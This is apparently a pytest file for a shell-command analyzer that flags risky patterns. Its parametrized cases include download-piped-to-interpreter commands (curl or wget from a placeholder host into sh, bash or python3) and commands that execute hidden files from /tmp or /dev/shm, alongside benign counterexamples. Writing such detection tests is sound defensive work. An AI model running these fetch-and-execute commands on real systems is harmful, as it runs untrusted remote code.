from __future__ import annotations

import pytest

from debledger.commands import analyze_command, executed_paths


def rules(command: str) -> list[str]:
    return [issue.rule for issue in analyze_command(command)]


@pytest.mark.parametrize(
    "command",
    [
        "curl -fsS http://203.0.113.7/u.sh | sh",
        "wget -qO- http://203.0.113.7/u.sh | bash",
        "curl http://x/y | sudo -E bash -s",
        "curl -s http://x/y|/bin/sh",
        'bash -c "$(curl -fsSL http://x/y)"',
        'eval "$(wget -qO- http://x/y)"',
        "source <(curl -s http://x/y)",
        "curl http://x/p.py | python3",
        "bash <(curl -s http://x/y)",
        'python3 -c "$(curl -fsSL http://x/y)"',
    ],
)
def test_download_piped_to_interpreter_is_flagged(command):
    assert "CMD-FETCH-EXEC" in rules(command)


@pytest.mark.parametrize(
    "command",
    [
        "curl -o /var/lib/app/data.json http://x/data.json",
        "curl -s http://x/health | grep ok",
        "wget -q http://x/f.tar.gz && tar xzf f.tar.gz",
        "echo curl is great | tee note.txt",
    ],
)
def test_ordinary_downloads_are_not_flagged(command):
    assert rules(command) == []


@pytest.mark.parametrize(
    "command",
    [
        "/dev/shm/.x",
        "/tmp/updater --daemon",
        "nohup /var/tmp/.k >/dev/null 2>&1 &",
        "sh /tmp/run.sh",
        "bash -c '/dev/shm/.x'",
        "FOO=1 setsid /tmp/a",
        "true && /dev/shm/b",
    ],
)
def test_execution_from_volatile_directories_is_flagged(command):
    assert "CMD-EXEC-TMPFS" in rules(command)


@pytest.mark.parametrize(
    "command",
    [
        "rm -rf /tmp/cache",
        "tar czf /tmp/backup.tgz /etc",
        "/usr/sbin/logrotate /etc/logrotate.conf",
        "find /tmp -mtime +7 -delete",
        "test -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.daily; }",
        "/usr/sbin/nginx -g 'daemon on; master_process on;'",
    ],
)
def test_mentioning_a_volatile_directory_is_not_executing_it(command):
    assert rules(command) == []


def test_executed_paths_follows_interpreter_script():
    assert "/tmp/run.sh" in executed_paths("python3 -u /tmp/run.sh")
